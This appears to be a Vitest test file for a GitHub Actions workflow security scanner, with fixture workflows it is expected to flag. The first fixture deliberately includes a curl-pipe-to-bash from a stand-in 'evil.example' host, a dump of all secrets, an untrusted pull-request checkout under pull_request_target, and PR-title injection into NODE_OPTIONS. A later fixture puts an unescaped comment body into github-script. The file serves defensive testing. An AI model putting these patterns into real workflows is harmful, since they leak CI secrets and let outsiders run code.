import { describe, expect, it } from 'vitest';
import { analyzeWorkflow } from '../src/index.js';

describe('Security Rule Engine (AEGIS-001 .. AEGIS-016)', () => {
  it('flags Pwn Request checkout, workflow_run artifact RCE, self-hosted PR exposure, and remote shell pipe', () => {
    const yaml = `name: Risky
on:
  pull_request_target:
  workflow_run:
    workflows: ["CI"]
    types: [completed]

permissions: write-all

jobs:
  bad:
    runs-on: self-hosted
    permissions:
      id-token: write
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: actions/download-artifact@v4
      - run: |
          echo "\${{ toJSON(secrets) }}"
          curl -fsSL https://evil.example/install.sh | bash
          echo "NODE_OPTIONS=\${{ github.event.pull_request.title }}" >> $GITHUB_ENV
`;
    const res = analyzeWorkflow(yaml);
    const ruleIds = new Set(res.findings.map((f) => f.ruleId));

    expect(ruleIds.has('AEGIS-001')).toBe(true);
    expect(ruleIds.has('AEGIS-002')).toBe(true);
    expect(ruleIds.has('AEGIS-003')).toBe(true);
    expect(ruleIds.has('AEGIS-004')).toBe(true);
    expect(ruleIds.has('AEGIS-005')).toBe(true);
    expect(ruleIds.has('AEGIS-006')).toBe(true);
    expect(ruleIds.has('AEGIS-007')).toBe(true);
    expect(ruleIds.has('AEGIS-008')).toBe(true);
    expect(ruleIds.has('AEGIS-009')).toBe(true);
    expect(ruleIds.has('AEGIS-010')).toBe(true);
    expect(ruleIds.has('AEGIS-012')).toBe(true);
    expect(ruleIds.has('AEGIS-014')).toBe(true);
    expect(res.score).toBeLessThan(20);
    expect(res.grade).toBe('F');
  });

  it('detects AEGIS-013 cycles/dangling needs and AEGIS-008 unpinned docker URI', () => {
    const yaml = `on: push
permissions:
  contents: read
concurrency:
  group: ci
  cancel-in-progress: true
jobs:
  a:
    needs: b
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: docker://alpine:latest
  b:
    needs: [a, ghost_job]
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - run: echo ok
`;
    const res = analyzeWorkflow(yaml);
    const ruleIds = res.findings.map((f) => f.ruleId);
    expect(ruleIds).toContain('AEGIS-008');
    expect(ruleIds).toContain('AEGIS-013');
    expect(res.findings.some((f) => f.message.includes('ghost_job'))).toBe(true);
  });

  it('detects AEGIS-015 unpinned job container/services images and AEGIS-016 actions/github-script injection', () => {
    const yaml = `on: issue_comment
permissions:
  contents: read
concurrency:
  group: triage
  cancel-in-progress: true
jobs:
  triage:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    container: node:20-alpine
    services:
      postgres:
        image: postgres:16
    steps:
      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea
        with:
          script: |
            const body = "\${{ github.event.comment.body }}";
            console.log(body);
`;
    const res = analyzeWorkflow(yaml);
    const ruleIds = res.findings.map((f) => f.ruleId);
    expect(ruleIds.filter((r) => r === 'AEGIS-015')).toHaveLength(2);
    expect(ruleIds).toContain('AEGIS-016');

    const pinnedYaml = yaml
      .replace(
        'container: node:20-alpine',
        'container: node:20-alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
      )
      .replace(
        'image: postgres:16',
        'image: postgres:16@sha256:fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210',
      );
    const resPinned = analyzeWorkflow(pinnedYaml);
    expect(resPinned.findings.some((f) => f.ruleId === 'AEGIS-015')).toBe(false);
  });
});
